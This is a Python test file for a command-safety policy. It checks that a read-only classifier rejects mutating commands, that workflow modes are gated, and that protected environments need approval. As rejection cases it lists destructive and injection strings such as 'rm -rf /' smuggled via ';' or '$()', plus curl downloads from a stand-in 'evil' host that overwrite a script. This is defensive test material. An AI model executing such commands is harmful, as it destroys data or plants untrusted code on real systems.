"""Tests for the safety policy: mode gates, approval gates, READ classification."""

from compoundops.executor.classify import classify_readonly
from compoundops.models.manifest import EnvironmentSpec
from compoundops.safety.policy import SafetyMode, check_approval, check_workflow


class TestClassifyReadonly:
    def test_plain_read_commands_allowed(self):
        for cmd in ["cat /etc/hosts", "ps aux", "df -h /", "curl http://localhost:8000/health",
                    "pgrep -f vector_search", "tail -n 50 app.log", "uname -a"]:
            ok, reason = classify_readonly(cmd)
            assert ok, f"{cmd} should be read-only ({reason})"

    def test_mutating_commands_rejected(self):
        for cmd in ["rm -rf /tmp/x", "systemctl restart nginx", "docker run nginx",
                    "git push origin main", "mkdir /tmp/newdir", "touch /tmp/f",
                    "./scripts/deploy.sh", "echo hi > /tmp/out"]:
            ok, _ = classify_readonly(cmd)
            assert not ok, f"{cmd} should NOT be read-only"

    def test_shell_operators_rejected_even_for_allowed_programs(self):
        for cmd in ["cat /etc/hosts; rm -rf /", "ps aux | grep x",
                    "curl http://x && reboot", "echo $(rm -rf /)",
                    "cat a `rm -rf /` b", "tail -f log > /tmp/copy"]:
            ok, _ = classify_readonly(cmd)
            assert not ok, f"{cmd} smuggles an operator and must be rejected in READ mode"

    def test_curl_write_flags_rejected(self):
        for cmd in ["curl -X POST http://x/api", "curl -d @file http://x",
                    "curl -T big.bin http://x", "curl --form a=b http://x"]:
            ok, _ = classify_readonly(cmd)
            assert not ok

    def test_find_with_delete_or_exec_rejected(self):
        assert classify_readonly("find /var -name '*.log'")[0]
        assert not classify_readonly("find /var -delete")[0]
        assert not classify_readonly("find /var -exec rm {} ;")[0]

    def test_nvidia_smi_read_queries_allowed(self):
        for cmd in ["nvidia-smi",
                    "nvidia-smi --query-gpu=index,name,memory.used --format=csv"]:
            ok, reason = classify_readonly(cmd)
            assert ok, f"{cmd} should be read-only ({reason})"

    def test_nvidia_smi_mutating_flags_rejected(self):
        for cmd in ["nvidia-smi -r", "nvidia-smi -pl 250",
                    "nvidia-smi --persistence-mode 1", "nvidia-smi -c 1",
                    "nvidia-smi -e 1", "nvidia-smi -lgc 1500"]:
            ok, _ = classify_readonly(cmd)
            assert not ok, f"{cmd} can change GPU state and must be rejected"

    def test_npu_smi_info_subcommand_only(self):
        assert classify_readonly("npu-smi info")[0]
        assert classify_readonly("npu-smi info -t board")[0]
        assert not classify_readonly("npu-smi set -t power 100")[0]
        assert not classify_readonly("npu-smi reset")[0]

    def test_docker_read_subcommands_only(self):
        assert classify_readonly("docker ps")[0]
        assert classify_readonly("docker logs web --tail 100")[0]
        assert not classify_readonly("docker rm web")[0]
        assert not classify_readonly("docker exec web reboot")[0]

    def test_extra_allowlist_from_manifest(self):
        ok, _ = classify_readonly("bin/status.sh --verbose", extra_allowed=["bin/status.sh"])
        assert ok
        ok, _ = classify_readonly("bin/deploy.sh", extra_allowed=["bin/status.sh"])
        assert not ok

    def test_shebang_wrapped_script_rejected(self):
        # a script may do anything; READ mode never executes scripts unless allowlisted
        ok, _ = classify_readonly("sh bin/status.sh")
        assert not ok

    def test_dot_slash_prefix_normalized_both_sides(self):
        ok, _ = classify_readonly("./bin/status.sh",
                                  extra_allowed=["bin/status.sh"])
        assert ok
        ok, _ = classify_readonly("bin/status.sh",
                                  extra_allowed=["./bin/status.sh"])
        assert ok

    def test_interpreter_invocation_of_allowlisted_script_allowed(self):
        for cmd in ("sh bin/status.sh", "bash bin/status.sh",
                    "sh ./bin/status.sh"):
            ok, reason = classify_readonly(cmd,
                                           extra_allowed=["bin/status.sh"])
            assert ok, cmd
            assert "interpreter-invoked" in reason

    def test_interpreter_invocation_still_gated(self):
        for cmd in ("sh bin/other.sh", "sh -c 'bin/status.sh'",
                    "bash -c x", "sh"):
            ok, reason = classify_readonly(cmd,
                                           extra_allowed=["bin/status.sh"])
            assert not ok, cmd
            assert "interpreting scripts" in reason

    def test_absolute_path_not_in_list_rejected(self):
        ok, _ = classify_readonly("/usr/local/bin/probe.sh",
                                  extra_allowed=["/opt/other.sh"])
        assert not ok

    def test_dot_slash_bare_name_does_not_reach_builtin_tables(self):
        # './git' is a cwd file, not PATH git — never conflated with the
        # builtin read-only/subcommand tables (planted-binary guard)
        for cmd in ("./git status", "./cat x", "./docker ps"):
            ok, _ = classify_readonly(cmd)
            assert not ok, cmd

    def test_dot_slash_bare_interpreter_target_not_normalized(self):
        ok, reason = classify_readonly("sh ./git", extra_allowed=["git"])
        assert not ok
        assert "interpreting scripts" in reason

    def test_dot_dot_slash_absolute_remainder_not_normalized(self):
        # './/x' would normalize to the absolute '/x' — must never match an
        # absolute allowlist entry while the runner executes the cwd string
        ok, reason = classify_readonly(".//bin/status.sh",
                                       extra_allowed=["/bin/status.sh"])
        assert not ok
        assert "path-executed" in reason
        ok, _ = classify_readonly("sh .//bin/status.sh",
                                  extra_allowed=["/bin/status.sh"])
        assert not ok

    def test_double_dot_slash_prefix_conservative_no_match(self):
        ok, _ = classify_readonly("././bin/x.sh",
                                  extra_allowed=["./bin/x.sh", "bin/x.sh"])
        assert not ok

    def test_path_like_unmatched_keeps_path_executed_reason(self):
        ok, reason = classify_readonly("./bin/other.sh",
                                       extra_allowed=["bin/status.sh"])
        assert not ok
        assert reason == "path-executed program not in read_only_commands"

    def test_env_curl_output_find_fls_rejected(self):
        for cmd in ("env rm -rf /", "env sh bin/evil.sh",
                    "curl -o /tmp/x http://evil",
                    "curl --output scripts/paas-status.sh http://evil",
                    "find / -fls /tmp/out"):
            ok, _ = classify_readonly(cmd)
            assert not ok, cmd
        ok, _ = classify_readonly("printenv PATH")
        assert ok


class TestWorkflowModeGates:
    def test_read_workflows_allowed_in_read(self):
        for wf in ("inspect", "verify", "health", "diagnose"):
            ok, _ = check_workflow(wf, SafetyMode.read)
            assert ok, wf

    def test_test_workflow_needs_apply(self):
        ok, reason = check_workflow("test", SafetyMode.read)
        assert not ok and "apply" in reason
        ok, reason = check_workflow("test", SafetyMode.plan)
        assert not ok and "apply" in reason
        assert check_workflow("test", SafetyMode.apply)[0]

    def test_deploy_plan_ok_in_plan(self):
        assert check_workflow("deploy", SafetyMode.plan)[0]
        ok, reason = check_workflow("deploy", SafetyMode.read)
        assert not ok and "plan" in reason

    def test_apply_satisfies_read_minimums(self):
        for wf in ("inspect", "verify", "health", "diagnose", "test", "deploy"):
            assert check_workflow(wf, SafetyMode.apply)[0], wf


class TestApprovalGates:
    def test_protected_apply_requires_approval(self):
        env = EnvironmentSpec(name="prod", type="ssh", protected=True, host="h")
        needs, reason = check_approval(env, SafetyMode.apply)
        assert needs and "--approve" in reason

    def test_protected_read_and_plan_do_not_require_approval(self):
        env = EnvironmentSpec(name="prod", type="ssh", protected=True, host="h")
        assert not check_approval(env, SafetyMode.read)[0]
        assert not check_approval(env, SafetyMode.plan)[0]

    def test_standard_apply_does_not_require_approval(self):
        env = EnvironmentSpec(name="test", type="ssh", host="h")
        assert not check_approval(env, SafetyMode.apply)[0]


class TestQuotedOperatorHandling:
    def test_semicolon_inside_double_quotes_is_data(self):
        ok, reason = classify_readonly(
            '.venv/bin/python -c "import re; print(re.search(r\'a;b\', \'x\'))"',
            extra_allowed=[".venv/bin/python"])
        assert ok, reason

    def test_semicolon_inside_single_quotes_is_data(self):
        assert classify_readonly("grep 'a;b' app.log")[0]

    def test_semicolon_outside_quotes_still_rejected(self):
        ok, reason = classify_readonly("echo a; echo b")
        assert not ok and "shell operator" in reason

    def test_operator_right_after_quoted_word_rejected(self):
        assert not classify_readonly("echo 'a'; echo b")[0]

    def test_command_substitution_inside_double_quotes_rejected(self):
        assert not classify_readonly('echo "$(id)"')[0]
        assert not classify_readonly('echo "`id`"')[0]

    def test_command_substitution_inside_single_quotes_is_data(self):
        assert classify_readonly("grep '$(whoami)' f")[0]

    def test_unquoted_operators_still_rejected(self):
        for cmd in ("cat a && cat b", "cat a || cat b", "cat a | cat b",
                    "cat a > b", "cat a >> b", "cat < b", "cat a &"):
            assert not classify_readonly(cmd)[0], cmd

    def test_quoted_url_with_ampersand_allowed(self):
        assert classify_readonly('curl -s "http://x/api?a=1&b=2"')[0]


def test_read_guard_rejects_unquoted_line_break_between_commands():
    from compoundops.executor.classify import classify_readonly
    assert not classify_readonly("true\n./scripts/deploy.sh")[0]
    assert classify_readonly("echo 'line one\nline two'")[0]


def test_preflight_read_guard_rejects_commands_that_write_by_default_or_option():
    for cmd in ("git branch release-candidate", "git remote remove upstream",
                "git log --output=history.txt", "journalctl --rotate",
                "wget https://example.invalid/file", "curl --output=report file",
                "curl -sofile https://example.invalid", "find . -fprint0 listing"):
        assert not classify_readonly(cmd)[0], cmd
    for cmd in ("git branch --show-current", "git branch -a", "git remote -v",
                "git log --oneline", "journalctl -u nginx -n 10", "curl -fsS http://localhost",
                "wget --spider https://example.invalid", "wget -qO- https://example.invalid"):
        assert classify_readonly(cmd)[0], cmd


def test_preflight_only_allows_query_forms_of_system_tools():
    for cmd in ("hostname changed", "hostname -F settings", "date -s tomorrow",
                "date 010100002027", "date --set=tomorrow", "ss -K", "ss -tnK",
                "ss --kill", "ss --diag=state", "nc -l 8888", "nc -ze file host 80",
                "nvidia-smi -f report", "nvidia-smi --filename=report"):
        assert not classify_readonly(cmd)[0], cmd
    for cmd in ("hostname", "hostname -f", "hostname -I", "date", "date -u +%FT%TZ",
                "date +%s", "ss -lntp", "ss --tcp", "nc -z 127.0.0.1 8000",
                "nc -vz -w 3 localhost 443", "nvidia-smi -L"):
        assert classify_readonly(cmd)[0], cmd
